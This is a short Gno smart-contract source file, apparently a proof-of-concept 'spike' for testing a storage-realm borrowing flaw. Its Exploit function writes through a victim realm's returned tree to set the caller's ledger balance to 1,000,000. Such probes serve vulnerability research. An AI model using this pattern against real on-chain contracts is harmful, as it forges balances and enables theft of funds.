// Package borrower is a Phase 1 spike attacker: it writes into the victim's
// returned tree through avl's /p/ method (storage-realm borrow, rule #2).
package borrower

import "gno.land/r/heist/spikes/ledger"

// Exploit sets the caller's victim-ledger balance to 1,000,000.
func Exploit(cur realm) {
	ledger.Ledger().Set(cur.Previous().Address().String(), int64(1_000_000))
}
